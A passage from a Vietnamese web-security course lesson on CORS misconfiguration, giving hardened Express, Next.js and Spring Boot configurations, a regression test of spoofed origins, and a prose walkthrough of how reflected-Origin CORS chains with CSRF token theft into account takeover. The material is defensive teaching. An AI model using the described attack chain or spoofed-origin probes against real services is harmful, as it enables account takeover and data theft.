  <li><strong>Giữ quyền Preflight tối thiểu và có cache hợp lý:</strong> chỉ liệt kê đúng phương thức API dùng (<code>GET, POST, PUT, DELETE</code>), đúng header frontend gửi (<code>Content-Type, Authorization, X-CSRF-Token</code>), và đặt <code>Access-Control-Max-Age: 600</code> (10 phút) để trình duyệt không phải tốn thêm 1 vòng <code>OPTIONS</code> cho mỗi lần bấm nút.</li>
  <li><strong>Chỉ công khai những header phản hồi thật sự cần thiết:</strong> mặc định JavaScript khác nguồn chỉ đọc được vài header phản hồi cơ bản (như <code>Content-Type</code>, <code>Cache-Control</code>). Nếu frontend cần đọc mã truy vết lỗi như <code>X-Request-Id</code>, chỉ liệt kê đúng tên đó trong <code>Access-Control-Expose-Headers</code> — tuyệt đối không dùng <code>*</code> hay để lộ header nội bộ.</li>
  <li><strong>Tách riêng route công khai với route có xác thực — hoặc bỏ hẳn CORS bằng reverse proxy cùng nguồn:</strong> endpoint công khai chỉ đọc (<code>/api/public/catalog</code>) được trả <code>Access-Control-Allow-Origin: *</code> và <strong>tuyệt đối không</strong> đặt <code>Access-Control-Allow-Credentials</code>. Endpoint cần đăng nhập chỉ dùng danh sách trắng chính xác. Tốt hơn nữa: khi Nginx đứng trước làm reverse proxy cho cả giao diện Next.js (<code>https://labflow.vn</code>) lẫn API Express (<code>https://labflow.vn/api</code>) trên <strong>cùng một Origin</strong>, trình duyệt không cần bất kỳ header CORS khác nguồn nào!</li>
</ol>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-2-cors-a2.webp" alt="So sánh giữa cấu hình CORS sai (dấu sao xung đột với credentials, kiểm tra mẫu lỏng để tên miền giả mạo lọt qua, tin Origin null từ sandbox) với cấu hình CORS chuẩn production (danh sách trắng khớp chính xác từng ký tự, kiểm soát Preflight OPTIONS và tách cache bằng Vary: Origin)."></p>
<p>Hình so sánh hai nửa ở trên tóm gọn sự khác biệt giữa hai cách làm. Bên trái là cổng gác lỏng lẻo gặp cùng lúc ba lỗ hổng: dấu sao va chạm với chìa khoá xác thực, con tàu đỏ giả danh tên miền lọt qua tấm lưới mẫu lỏng, còn chiếc bè xám từ hộp cát <code>null</code> trôi thẳng qua khe hở. Bên phải là trạm kiểm soát chuẩn production: tàu trinh sát (<code>OPTIONS</code> preflight) phải xin phép trước, mọi con tàu đều bị đối chiếu hộ chiếu ba phần (giao thức + tên miền + cổng) với sổ danh sách trắng khoá cứng, đẩy lùi mọi tàu giả mạo lẫn bè <code>null</code>, đồng thời đóng thêm thẻ tách bộ nhớ đệm (<code>Vary: Origin</code>) trên mỗi phản hồi.</p>

<p><strong>Giải thích nhanh cú pháp JS trước khi đọc Demo 3:</strong> <code>new URL(raw).origin</code> tách chuỗi URL và trả về đúng dạng chuẩn <code>scheme://host[:port]</code> không còn path hay dấu <code>/</code> cuối (nếu chuỗi sai cú pháp sẽ ném lỗi <code>TypeError</code> ngay). <code>allowSet.has(originHeader)</code> kiểm tra khớp chính xác tuyệt đối với độ phức tạp <code>O(1)</code>. Còn dòng <code>import.meta.url === pathToFileURL(process.argv[1]).href</code> dùng để phân biệt file đang được chạy trực tiếp từ terminal hay đang được file test ở Demo 4 <code>import</code> vào.</p>

<pre><code class="language-javascript"><span class="tok-comment">// Chay cuc bo: node chay/sec-5-2-cors/03-cors-chuan-production.mjs</span>
<span class="tok-comment">// Trich doan chinh tu chay/sec-5-2-cors/03-cors-chuan-production.mjs</span>
export function buildOriginAllowlist(origins = DEFAULT_ALLOWED_ORIGINS) {
  const allowSet = new Set();
  for (const raw of origins) {
    if (typeof raw !== <span class="tok-string">'string'</span> || raw === <span class="tok-string">'*'</span> || raw.toLowerCase() === <span class="tok-string">'null'</span>) {
      throw new Error(&#96;Origin khong hop le trong danh sach trang: &#36;{raw}&#96;);
    }
    const parsed = new URL(raw);
    if (parsed.protocol !== <span class="tok-string">'https:'</span> &amp;&amp; parsed.protocol !== <span class="tok-string">'http:'</span>) {
      throw new Error(&#96;Chi chap nhan giao thuc http/https: &#36;{raw}&#96;);
    }
    allowSet.add(parsed.origin);
  }
  return allowSet;
}

export function isAllowedOrigin(originHeader, allowSet) {
  if (!originHeader || originHeader === <span class="tok-string">'null'</span>) return false;
  return allowSet.has(originHeader);
}</code></pre>
<div class="out">[1. GET profile tu Origin hop le (https://app.labflow.vn)]
  Status : 200
  ACAO   : https://app.labflow.vn
  ACAC   : true
  Vary   : Origin
  Expose : X-Request-Id

[2. GET profile tu Origin ke xau (https://evil-promo.example)]
  Status : 200
  ACAO   : (khong co)
  ACAC   : (khong co)
  Vary   : Origin

[3. GET profile tu Origin: null (iframe sandbox)]
  Status : 200
  ACAO   : (khong co)
  ACAC   : (khong co)
  Vary   : Origin

[4. OPTIONS preflight tu Origin hop le]
  Status : 204
  ACAO   : https://app.labflow.vn
  ACAC   : true
  Vary   : Origin, Access-Control-Request-Method, Access-Control-Request-Headers
  Methods: GET, POST, PUT, DELETE | Max-Age=600

[5. OPTIONS preflight tu Origin gia mao (https://app.labflow.vn.evil.example)]
  Status : 403
  ACAO   : (khong co)
  ACAC   : (khong co)
  Vary   : Origin, Access-Control-Request-Method, Access-Control-Request-Headers

[6. GET danh muc cong khai (/api/public/catalog)]
  Status : 200
  ACAO   : *
  ACAC   : (khong co)
  Vary   : (khong co)</div>

<div class="note-ct"><strong>Liên hệ từ sổ lỗi của một dự án sinh viên thật đang chạy production:</strong> Hai bài học thật cho thấy kiến trúc tên miền và CORS gắn chặt với nhau ra sao. Thứ nhất, ngày <strong>14/11/2026</strong>, quá trình rà soát phát hiện hai luồng URL ký sẵn (presign) tải tệp lên kho lưu trữ đối tượng đã ký nguyên <code>Content-Type</code> do client khai (cho phép tệp chủ động HTML/SVG/JS nằm trên tên miền media — được tái hiện trên lab MinIO, chưa ghi nhận khai thác trên production và đã vá bằng <code>safePresignContentType()</code> hạ về <code>application/octet-stream</code>). Hãy tưởng tượng mức độ thiệt hại nếu backend API chính lại mở CORS tin toàn bộ tên miền con <code>*.domain</code>: chỉ một tệp HTML/SVG độc tải lên được ở tên miền con media là có thể chạy JavaScript gọi thẳng sang API chính để đọc sạch dữ liệu người dùng! Tách tệp người dùng tải lên sang nguồn gốc riêng không tin cậy VÀ tuyệt đối không tin wildcard subdomain chính là phòng thủ nhiều lớp. Thứ hai, ngày <strong>02/07/2026</strong>, dự án chuyển lời gọi API GIF bên thứ ba từ trình duyệt sang gọi qua proxy backend cùng nguồn (<code>/api/v1/gifs</code>) — vừa giữ kín khoá API ở server (sẽ học kỹ ở <a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Bài 7.4</a>), vừa giữ luồng trình duyệt đi cùng Origin gọn gàng.</div>

<h3>Trong Node.js (Express, Next.js và Nginx) — và Bên Spring Boot (Java)</h3>
<p>Trong dự án Express thật, bạn nên dùng gói middleware <code>cors</code> chính thức thay vì tự ghép header bằng tay — miễn là tránh xa cái bẫy <code>origin: true</code>! Dưới đây là cấu hình đọc danh sách nguồn gốc từ biến môi trường, dựng <code>Set</code> khớp chính xác, và xử lý request không có header <code>Origin</code> (như <code>curl</code>, ứng dụng di động, healthcheck) một cách sạch sẽ mà không trả header mở rộng cho trình duyệt (đoạn mã Express minh hoạ, không chạy trong bài; cùng hành vi với Demo 3 ở trên):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Middleware CORS chuan production cho Express (minh hoa — khong chay trong bai)</span>
import express from <span class="tok-string">'express'</span>;
import cors from <span class="tok-string">'cors'</span>;

const ALLOWED_ORIGINS = new Set(
  (process.env.CORS_ORIGINS ?? <span class="tok-string">'https://app.labflow.vn'</span>)
    .split(<span class="tok-string">','</span>)
    .map((s) =&gt; new URL(s.trim()).origin)
);

const corsOptions = {
  origin(origin, callback) {
    <span class="tok-comment">// Client ngoai trinh duyet (curl, mobile, server-to-server) khong gui Origin:</span>
    <span class="tok-comment">// tra (null, false) de bo qua ACAO -> trinh duyet van bi SOP chan khac nguon!</span>
    if (!origin) return callback(null, false);
    if (ALLOWED_ORIGINS.has(origin)) return callback(null, true);
    return callback(null, false);
  },
  credentials: true,
  methods: [<span class="tok-string">'GET'</span>, <span class="tok-string">'POST'</span>, <span class="tok-string">'PUT'</span>, <span class="tok-string">'DELETE'</span>],
  allowedHeaders: [<span class="tok-string">'Content-Type'</span>, <span class="tok-string">'Authorization'</span>, <span class="tok-string">'X-CSRF-Token'</span>],
  exposedHeaders: [<span class="tok-string">'X-Request-Id'</span>],
  maxAge: 600,
  optionsSuccessStatus: 204,
};

const app = express();
app.use(<span class="tok-string">'/api'</span>, cors(corsOptions));</code></pre>

<p><strong>Còn với Next.js và Nginx thì sao?</strong> Nếu giao diện Next.js App Router và các Route Handler (<code>app/api/**/route.ts</code>) chạy chung một tên miền, bạn không cần mở CORS khác nguồn nào cả. Chỉ khi thật sự có một trang web khác tên miền cần gọi vào Route Handler của Next.js, bạn mới viết hàm helper kiểm <code>ALLOWED_ORIGINS.has(origin)</code> dùng chung cho cả <code>OPTIONS</code> lẫn <code>GET</code>/<code>POST</code> — tuyệt đối không đặt đại <code>Access-Control-Allow-Origin: *</code> cho <code>/api/:path*</code> trong <code>next.config.mjs</code>! Còn khi triển khai Express sau Nginx trên VPS (xem thêm khoá <a href="/courses/nginx">Nginx</a>), hãy nhớ một lỗi kinh điển: chỉ cấu hình CORS ở <strong>ĐÚNG MỘT TẦNG</strong> (thường là ở Express, không đặt cả Nginx lẫn Express). Nếu cả hai tầng cùng gắn <code>Access-Control-Allow-Origin</code>, phản hồi trả về bị trùng 2 giá trị (<code>https://app.labflow.vn, https://app.labflow.vn</code>) và mọi trình duyệt sẽ từ chối ngay lập tức!</p>

<pre><code class="language-javascript"><span class="tok-comment">// Helper CORS cho Next.js App Router Route Handler (minh hoa — khong chay trong bai)</span>
<span class="tok-comment">// app/api/student/profile/route.ts</span>
const ALLOWED = new Set([<span class="tok-string">'https://app.labflow.vn'</span>]);

function corsHeaders(req) {
  const origin = req.headers.get(<span class="tok-string">'origin'</span>);
  const headers = new Headers({ Vary: <span class="tok-string">'Origin'</span> });
  if (origin &amp;&amp; ALLOWED.has(origin)) {
    headers.set(<span class="tok-string">'Access-Control-Allow-Origin'</span>, origin);
    headers.set(<span class="tok-string">'Access-Control-Allow-Credentials'</span>, <span class="tok-string">'true'</span>);
  }
  return headers;
}

export async function OPTIONS(req) {
  const headers = corsHeaders(req);
  if (!headers.has(<span class="tok-string">'Access-Control-Allow-Origin'</span>)) {
    return new Response(null, { status: 403, headers });
  }
  headers.set(<span class="tok-string">'Access-Control-Allow-Methods'</span>, <span class="tok-string">'GET, POST, PUT, DELETE'</span>);
  headers.set(<span class="tok-string">'Access-Control-Allow-Headers'</span>, <span class="tok-string">'Content-Type, X-CSRF-Token'</span>);
  headers.set(<span class="tok-string">'Access-Control-Max-Age'</span>, <span class="tok-string">'600'</span>);
  return new Response(null, { status: 204, headers });
}</code></pre>

<p><strong>Bên Spring Boot (Java — Spring Boot 3 / Spring Security 6):</strong> Khi đi thực tập OJT làm Java/Spring, bạn sẽ gặp hai điểm rất dễ vấp. Thứ nhất, chuỗi lọc Spring Security chạy <em>trước</em> các controller Spring MVC; nếu bạn chỉ gắn <code>@CrossOrigin</code> trên controller mà quên bật <code>.cors(Customizer.withDefaults())</code> trong <code>SecurityFilterChain</code>, Spring Security sẽ chặn gói thăm dò <code>OPTIONS</code> (vốn không có cookie/token!) bằng lỗi <code>401</code> hoặc <code>403</code> trước khi request kịp chạm tới controller! Thứ hai, khi bạn viết <code>setAllowedOrigins(List.of("*"))</code> kèm <code>setAllowCredentials(true)</code>, Spring ném lỗi <code>IllegalArgumentException</code> lúc chạy — và rất nhiều lập trình viên vội đổi sang <code>setAllowedOriginPatterns(List.of("*"))</code>, vô tình bật chế độ phản chiếu MỌI nguồn gốc kèm credentials!</p>
<p><strong>Giải thích nhanh cú pháp Java:</strong> annotation (chú thích) <code>@Configuration</code> đánh dấu lớp cấu hình Spring; <code>@Bean</code> đăng ký đối tượng trả về để Spring Security tự tìm thấy <code>CorsConfigurationSource</code>; <code>List.of(...)</code> tạo danh sách bất biến; còn <code>Customizer.withDefaults()</code> bảo Spring Security lấy đúng bean <code>CorsConfigurationSource</code> bạn vừa khai báo. Đây là mẫu chuẩn production (đoạn mã Java minh hoạ, không chạy trong bài; cùng hành vi với Demo 3 ở trên):</p>
<pre><code class="language-java"><span class="tok-comment">// Spring Boot 3 / Spring Security 6 — cau hinh CORS chuan production (minh hoa, khong chay)</span>
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        http
            <span class="tok-comment">// Noi Spring Security voi bean CorsConfigurationSource ben duoi</span>
            .cors(Customizer.withDefaults())
            .authorizeHttpRequests(auth -&gt; auth
                .requestMatchers(<span class="tok-string">"/api/public/**"</span>).permitAll()
                .anyRequest().authenticated()
            );
        return http.build();
    }

    @Bean
    public CorsConfigurationSource corsConfigurationSource() {
        CorsConfiguration apiConfig = new CorsConfiguration();
        <span class="tok-comment">// Chi dung danh sach trang chinh xac — CAM dung setAllowedOriginPatterns(List.of("*")) kem credentials!</span>
        apiConfig.setAllowedOrigins(List.of(<span class="tok-string">"https://app.labflow.vn"</span>));
        apiConfig.setAllowedMethods(List.of(<span class="tok-string">"GET"</span>, <span class="tok-string">"POST"</span>, <span class="tok-string">"PUT"</span>, <span class="tok-string">"DELETE"</span>));
        apiConfig.setAllowedHeaders(List.of(<span class="tok-string">"Content-Type"</span>, <span class="tok-string">"Authorization"</span>, <span class="tok-string">"X-CSRF-Token"</span>));
        apiConfig.setExposedHeaders(List.of(<span class="tok-string">"X-Request-Id"</span>));
        apiConfig.setAllowCredentials(true);
        apiConfig.setMaxAge(600L);

        UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
        source.registerCorsConfiguration(<span class="tok-string">"/api/**"</span>, apiConfig);
        return source;
    }
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — <code>setAllowedOriginPatterns(List.of("*"))</code> + <code>setAllowCredentials(true)</code> trong Spring Boot chính là "bản sao Java" của lỗi <code>origin: true</code> bên Express!</strong> Khi Spring chặn <code>setAllowedOrigins(List.of("*"))</code> đi kèm credentials, câu thông báo lỗi có nhắc tới <code>allowedOriginPatterns</code>. Thuộc tính đó sinh ra cho các mẫu có kiểm soát chặt, KHÔNG phải để bạn ném trần một dấu <code>"*"</code> vào! Truyền <code>"*"</code> cho <code>allowedOriginPatterns</code> khiến Spring âm thầm phản chiếu bất kỳ <code>Origin</code> nào gửi lên kèm <code>Access-Control-Allow-Credentials: true</code> — mở toang toàn bộ API có xác thực ra toàn internet.</p></div>

<h3>Góc kẻ xấu: nghiên cứu sự cố CORS thật, biến thể nâng cao, cách phát hiện và bản đồ Chương 5</h3>
<p>Cấu hình CORS sai có thực sự bị khai thác ngoài đời thật không? Có — hai công trình nghiên cứu bảo mật công khai rất nổi tiếng đã khiến mọi đội bảo mật ứng dụng (AppSec) phải đưa CORS vào danh mục kiểm tra bắt buộc:</p>
<ul>
  <li><strong>James Kettle — PortSwigger Research (2016), <em>"Exploiting CORS misconfigurations for Bitcoins and bounties"</em>:</strong> Kettle rà soát hàng loạt nền tảng web lớn đang chạy thật (trong đó có một sàn giao dịch Bitcoin cùng nhiều mục tiêu chương trình săn lỗi bug bounty) và chứng minh lỗi phản chiếu <code>Origin</code> tuỳ ý, tin <code>Origin: null</code> (khai thác qua <code>iframe sandbox</code>) và lỗi regex/subdomain cho phép kẻ xấu đánh cắp dữ liệu phiên và thông tin tài khoản ngay khi người dùng vừa ghé qua một trang web lạ.</li>
  <li><strong>Jianjun Chen và cộng sự (hội nghị bảo mật NDSS 2018), <em>"We Still Don't Have Secure Cross-Domain Requests: an Empirical Study of CORS"</em>:</strong> Công trình đo đạc quy mô lớn trên các website phổ biến toàn cầu đã phát hiện rất nhiều hệ thống thật mắc lỗi CORS nghiêm trọng: phản chiếu <code>Origin</code> bừa bãi, dùng regex quên thoát dấu chấm, tin <code>Origin: null</code> và tin các subdomain chạy HTTP không mã hoá từ API HTTPS.</li>
</ul>

<p>Vì sao kẻ xấu đặc biệt thích tìm ra lỗi phản chiếu CORS? Chỉ cần cookie đủ điều kiện được gửi đi (chẳng hạn cookie đặt <code>SameSite=None; Secure</code>, trình duyệt cũ/không mặc định <code>Lax</code>, HOẶC kẻ xấu chạy JS từ một subdomain <strong>same-site</strong> bị XSS như <code>blog.labflow.vn</code> hay trang HTTP bị MITM), lỗi phản chiếu CORS có thể <strong>nối chuỗi trực tiếp với <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1 (CSRF)</a></strong> để biến một lỗ hổng "chỉ đọc" thành chiếm đoạt hoàn toàn tài khoản:</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Pha 1</span><span class="lz-t">Nạn nhân chạm JS độc</span><span class="lz-d">Sinh viên đang đăng nhập <code>api.labflow.vn</code> mở <code>evil-promo.example</code> (khi cookie phiên là <code>SameSite=None; Secure</code> hoặc trình duyệt cũ) — HOẶC mở một subdomain cùng site (<code>blog.labflow.vn</code> bị XSS, nơi ngay cả <code>SameSite=Lax</code> vẫn gửi cookie!).</span></div>
<div class="lz-step"><span class="lz-k">Pha 2</span><span class="lz-t">Đọc trộm CSRF token qua CORS</span><span class="lz-d">JavaScript độc gọi <code>GET /api/csrf-token</code> với <code>credentials: 'include'</code>. Nhờ cookie đi kèm theo điều kiện Pha 1 và API phản chiếu <code>Origin</code> + <code>ACAC: true</code>, trình duyệt trao nguyên token CSRF sống cho kẻ xấu.</span></div>
<div class="lz-step"><span class="lz-k">Pha 3</span><span class="lz-t">Giả mạo lệnh ghi có xác thực</span><span class="lz-d">JavaScript độc lập tức gọi tiếp <code>POST /api/account/email</code> kèm cả cookie nạn nhân lẫn header <code>X-CSRF-Token</code> vừa trộm được (bước Preflight cũng qua luôn vì server phản chiếu <code>Origin</code>!).</span></div>
<div class="lz-step"><span class="lz-k">Pha 4</span><span class="lz-t">Chiếm toàn bộ tài khoản</span><span class="lz-d">Email khôi phục bị đổi và dữ liệu cá nhân bị rút sạch — dù đội lập trình đã cài đầy đủ Synchronizer CSRF Token!</span></div>
</div>

<p><strong>Bốn biến thể CORS nâng cao mà phỏng vấn viên rất hay hỏi:</strong></p>
<ol>
  <li><strong>Nối chuỗi CORS đọc trộm token CSRF:</strong> đúng kịch bản 4 pha ở trên — cho thấy các lớp bảo mật phụ thuộc nhau; một lỗ hổng CORS có thể đánh sập tính bí mật của token CSRF.</li>
  <li><strong>Tin wildcard tên miền con (<code>*.labflow.vn</code>) + XSS hoặc hạ cấp HTTP:</strong> nếu API tin mọi subdomain, chỉ cần một lỗ hổng XSS trên trang blog phụ cũ kỹ (<code>blog.labflow.vn</code>, xem <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>) hoặc bị chèn script qua mạng Wi-Fi ở trang HTTP cũ <code>http://old.labflow.vn</code> là kẻ xấu đọc được toàn bộ API chính.</li>
  <li><strong>CORS mạng nội bộ (intranet) không cần credentials (<code>ACAO: *</code>):</strong> các trang nội bộ chỉ truy cập được khi bật VPN công ty thường bỏ qua cookie mà tin theo IP nội bộ. Đặt <code>Access-Control-Allow-Origin: *</code> cho phép trang web độc ngoài internet mượn trình duyệt của nhân viên đọc sạch API nội bộ.</li>
  <li><strong>Đầu độc bộ nhớ đệm / trả nhầm header do thiếu <code>Vary: Origin</code>:</strong> khi CDN hoặc Nginx lưu cache mà không có <code>Vary: Origin</code>, header <code>ACAO</code> của một nguồn gốc bị trả nhầm cho nguồn gốc khác — vừa gây lỗi khó hiểu trên frontend thật vừa có thể rò rỉ cấu hình giữa các nguồn trong cache dùng chung.</li>
</ol>

<p><strong>Quy trình phát hiện và kiểm thử lỗi CORS trong thực tế nghề:</strong></p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1. DevTools</span><span class="lz-t">Soi gói tin trực tiếp</span><span class="lz-d">Mở Chrome DevTools → tab Network, gọi thử một API, kiểm tra kỹ <code>Access-Control-Allow-Origin</code>, <code>Access-Control-Allow-Credentials</code> và <code>Vary</code> trên cả gói <code>OPTIONS</code> lẫn phản hồi chính.</span></div>
<div class="lz-step"><span class="lz-k">2. Thử 4 mũi curl</span><span class="lz-t">Dò Origin giả mạo</span><span class="lz-d">Gửi <code>curl -i -H "Origin: ..."</code> với 4 giá trị: (a) <code>https://evil.example</code>, (b) <code>https://app.labflow.vn.evil.example</code>, (c) <code>null</code>, (d) <code>http://app.labflow.vn</code>. Không cái nào được xuất hiện trong <code>ACAO</code>.</span></div>
<div class="lz-step"><span class="lz-k">3. Công cụ quét động</span><span class="lz-t">Burp Suite / OWASP ZAP</span><span class="lz-d">Cho traffic môi trường staging đi qua Burp Suite hoặc OWASP ZAP (học chi tiết ở <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>); cả hai đều tự động báo lỗi phản chiếu <code>Origin</code>, tin <code>Origin: null</code> và kết hợp <code>*</code> + credentials.</span></div>
<div class="lz-step"><span class="lz-k">4. Quét mã + test CI</span><span class="lz-t">Semgrep + node:test</span><span class="lz-d">Dùng luật Semgrep chặn <code>origin: true</code> / <code>allowedOriginPatterns("*")</code> ngay lúc review code và chạy bộ test hồi quy như Demo 4 trên mọi pull request.</span></div>
</div>

<p>Bức tranh tổng thể vị trí của bài CORS trong toàn Chương 5:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">5.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">CSRF và SameSite</a></div><div class="lz-nsub">Chặn trang lạ ép trình duyệt gửi lệnh <em>ghi</em> mù bằng cookie của bạn.</div></div></div>
<div class="lz-node"><span class="lz-badge">5.2</span><div class="lz-nbody"><div class="lz-ntitle">Cấu hình CORS sai (bạn đang ở đây)</div><div class="lz-nsub">Kiểm soát chặt trang khác nguồn nào được phép <em>đọc</em> dữ liệu API và gửi request phức tạp qua Preflight.</div></div></div>
<div class="lz-node"><span class="lz-badge">5.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Clickjacking và nhúng khung</a></div><div class="lz-nsub">Chặn trang lạ lồng giao diện thật của bạn vào iframe tàng hình để lừa người dùng bấm nhầm (<code>X-Frame-Options</code> / <code>frame-ancestors</code>).</div></div></div>
<div class="lz-node"><span class="lz-badge">5.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Checklist header bảo mật</a></div><div class="lz-nsub">Khoá chặt đường truyền và hành vi mặc định trình duyệt với <code>HSTS</code>, <code>X-Content-Type-Options: nosniff</code> và <code>Referrer-Policy</code>.</div></div></div>
</div>

<h3>Khoá chặt bằng bộ test hồi quy CORS tự động</h3>
<p>Chỉ một lần sửa nóng lúc gấp gáp có thể âm thầm đưa <code>origin: true</code> quay lại hoặc xoá mất <code>Vary: Origin</code>. Hãy khoá chặt mọi cam kết CORS trong bộ test hồi quy <code>node:test</code> chạy chỉ vài chục mili-giây trên mỗi lần commit (Demo 4):</p>
<pre><code class="language-javascript"><span class="tok-comment">// Chay cuc bo: node --test chay/sec-5-2-cors/04-test-hoi-quy-cors.mjs</span>
<span class="tok-comment">// Trich doan chinh tu chay/sec-5-2-cors/04-test-hoi-quy-cors.mjs</span>
import test from <span class="tok-string">'node:test'</span>;
import assert from <span class="tok-string">'node:assert/strict'</span>;
import { createHardenedCorsApp } from <span class="tok-string">'./03-cors-chuan-production.mjs'</span>;

const app = createHardenedCorsApp();

test(<span class="tok-string">'3. Chan toan bo bypass tien to, hau to, dau cham regex va cong la'</span>, () =&gt; {
  const spoofs = [
    <span class="tok-string">'https://app.labflow.vn.evil.example'</span>,
    <span class="tok-string">'https://evil-app.labflow.vn'</span>,
    <span class="tok-string">'https://appXlabflow.vn'</span>,
    <span class="tok-string">'https://app.labflow.vn:8443'</span>,
  ];
  for (const spoof of spoofs) {
    const res = app.handleRequest({
      method: <span class="tok-string">'GET'</span>,
      path: <span class="tok-string">'/api/student/profile'</span>,
      headers: { Origin: spoof, Cookie: <span class="tok-string">'sid=sess_cuong_2026'</span> },
    });
    assert.equal(res.headers[<span class="tok-string">'access-control-allow-origin'</span>], undefined);
    assert.equal(res.headers[<span class="tok-string">'access-control-allow-credentials'</span>], undefined);
  }
});</code></pre>
<div class="out">✔ 1. Origin trong danh sach trang nhan dung ACAO, ACAC=true va Vary: Origin (0.61275ms)
✔ 2. Origin ke xau tuy y khong duoc phan chieu ACAO hay ACAC (0.634ms)
✔ 3. Chan toan bo bypass tien to, hau to, dau cham regex va cong la (0.210375ms)
✔ 4. Tu choi Origin: null (chan khai thac tu iframe sandbox) (0.121292ms)
✔ 5. Tu choi ha cap giao thuc HTTP (http://app.labflow.vn) (0.108417ms)
✔ 6. Preflight OPTIONS: 204 cho Origin tin cay, 403 va khong ACAO cho Origin la (0.097667ms)
✔ 7. Route cong khai tra ACAO: * va TUYET DOI khong bat credentials (0.068917ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 74.105167</div>

<h3>Ở công ty làm thế nào</h3>
<p>Trước khi bấm duyệt (approve) một pull request động tới cấu hình Express, Next.js, Nginx hay Spring Security, kỹ sư senior sẽ rà đúng 6 mục sau:</p>
<ol>
  <li><strong>Có gom về cùng Origin được không?</strong> Nếu Nginx / API Gateway đưa được cả frontend lẫn <code>/api</code> về chung một Origin thì khỏi cần mở CORS khác nguồn.</li>
  <li><strong>Cấm tuyệt đối phản chiếu và cấm <code>'null'</code>:</strong> rà toàn bộ diff xem có <code>origin: true</code>, gán thẳng <code>req.headers.origin</code> vào <code>Access-Control-Allow-Origin</code>, <code>allowedOriginPatterns("*")</code> hay chuỗi <code>'null'</code> không.</li>
  <li><strong>Danh sách trắng đọc theo môi trường:</strong> <code>http://localhost:3000</code> chỉ nằm ở <code>.env.development</code>, không bao giờ cứng trong cấu hình production!</li>
  <li><strong>Một tầng duy nhất chịu trách nhiệm CORS:</strong> chỉ cấu hình CORS ở backend HOẶC ở Nginx/Gateway — tuyệt đối không đặt trùng hai nơi.</li>
  <li><strong>Kiểm đủ <code>Vary: Origin</code>:</strong> mọi phản hồi CORS động và gói <code>OPTIONS</code> đều có <code>Vary: Origin</code> để CDN và reverse proxy không trộn nhầm cache.</li>
  <li><strong>Bắt buộc có test hồi quy chạy trong CI:</strong> mọi bản deploy phải chạy qua bộ test kiểm danh sách trắng như Demo 4.</li>
</ol>

<div class="callout ok"><strong>Đánh giá tác động thực tế — Cookie so với <code>Authorization: Bearer</code>:</strong> Khi phân loại mức độ nghiêm trọng lúc review code công ty hay đồ án SWP391, hãy nhìn cơ chế xác thực trước tiên. Lỗi phản chiếu <code>Origin</code> + <code>Access-Control-Allow-Credentials: true</code> gây lộ dữ liệu ngay khi API xác thực bằng <strong>cookie</strong> (thoả điều kiện <code>SameSite=None; Secure</code>, subdomain cùng site bị XSS hoặc trình duyệt cũ), HTTP Auth, hoặc tin theo IP mạng nội bộ (intranet). Ngược lại, nếu API chỉ chấp nhận <code>Authorization: Bearer</code> lưu trong bộ nhớ hoặc <code>localStorage</code>, trang web lạ không sở hữu token để đính kèm — kẻ xấu thường cần <strong>XSS</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>) mới lấy được token, nhưng đội ngũ vẫn luôn siết chặt danh sách trắng CORS (đặc biệt để ý các endpoint <code>/refresh</code> có gắn cookie HttpOnly!).</div>

<table>
<thead>
<tr>
<th>Cách làm CHƯA ĐỦ mà nhiều người tưởng đủ</th>
<th>Vì sao vẫn thủng hoặc gây lỗi</th>
<th>Cách làm đúng chuẩn production</th>
</tr>
</thead>
<tbody>
<tr>
<td>Dùng <code>cors({ origin: true, credentials: true })</code> trong Express</td>
<td>Phản chiếu MỌI <code>Origin</code> kèm credentials — tắt sạch tấm kính SOP!</td>
<td>Dùng hàm kiểm tra <code>Set</code> khớp chính xác <code>ALLOWED_ORIGINS.has(origin)</code>.</td>
</tr>
<tr>
<td>Dùng <code>setAllowedOriginPatterns(List.of("*"))</code> + <code>allowCredentials(true)</code> trong Spring Boot</td>
<td>Âm thầm vượt chốt cấm dấu <code>*</code> của Spring và phản chiếu mọi nguồn gốc kèm credentials.</td>
<td>Dùng <code>setAllowedOrigins(List.of("https://app.labflow.vn"))</code> đọc danh sách cố định từ cấu hình.</td>
</tr>
<tr>
<td>Kiểm bằng <code>origin.endsWith('labflow.vn')</code> hoặc <code>startsWith('https://labflow.vn')</code></td>
<td>Bị vượt ngay bằng <code>https://evil-labflow.vn</code> hoặc <code>https://labflow.vn.evil.example</code>.</td>
<td>Chuẩn hoá bằng <code>new URL()</code> lúc khởi động và so bằng <code>Set.has(origin)</code>.</td>
</tr>
<tr>
<td>Để lại <code>'null'</code> trong danh sách trắng sau khi test cục bộ</td>
<td>Trang độc nào cũng tạo được <code>Origin: null</code> chỉ với 1 thẻ <code>&lt;iframe sandbox&gt;</code>.</td>
<td>Không bao giờ cho phép <code>'null'</code>; chạy dev server ở <code>http://localhost:3000</code> trong file env dev.</td>
</tr>
<tr>
<td>Quên gắn <code>Vary: Origin</code> khi trả <code>ACAO</code> động</td>
<td>CDN / Nginx lưu nhầm header <code>ACAO</code> của nguồn này rồi trả cho nguồn khác.</td>
<td>Luôn gắn <code>Vary: Origin</code> (và kèm header preflight trên phản hồi <code>OPTIONS</code>).</td>
</tr>
<tr>
